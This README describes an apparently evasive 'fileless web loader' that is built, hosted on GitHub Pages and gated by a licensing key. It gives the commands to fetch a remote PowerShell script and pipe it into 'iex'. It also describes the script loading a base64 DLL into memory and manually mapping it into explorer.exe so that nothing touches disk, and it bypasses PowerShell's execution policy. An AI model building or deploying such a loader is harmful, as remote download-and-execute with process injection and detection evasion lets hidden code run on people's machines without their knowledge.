# fileless web loader

GitHub Pages (source: `/docs`) serves:

- `run.ps1` — one-line loader
- `payload.b64` — base64 of `AstaInternalFileless.dll`, never a file on the runner's disk
- `index.html` — landing page

## Build

On a machine with the MinGW-w64 toolchain on PATH:

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -File .\build_fileless_web.ps1 `
  -BaseUrl 'https://<user>.github.io/<repo>/fileless' `
  -Worker  'https://asta-licensing.nestaware.workers.dev'
```

This compiles the payload, base64s it into `docs/fileless/payload.b64`, and stamps
the real URLs into `run.ps1` and `index.html`.

## Run

```powershell
$env:ASTA_KEY = 'ASTA-...'
irm https://<user>.github.io/<repo>/fileless/run.ps1 | iex
```

The script checks the key against `/validate` (ECDSA-P256 signature verified with
the embedded public key), fetches the payload as base64 into memory, manually maps
it into `explorer.exe`, and exits PowerShell. No EXE or DLL is written to disk.

## Notes

- Change `$PubHex` in `run.ps1` to your own `PUB_XY_HEX` from `worker/gen-keys.mjs`.
- Change `$Worker` to your deployed Worker origin.
- `payload.b64` is generated, not committed by hand.
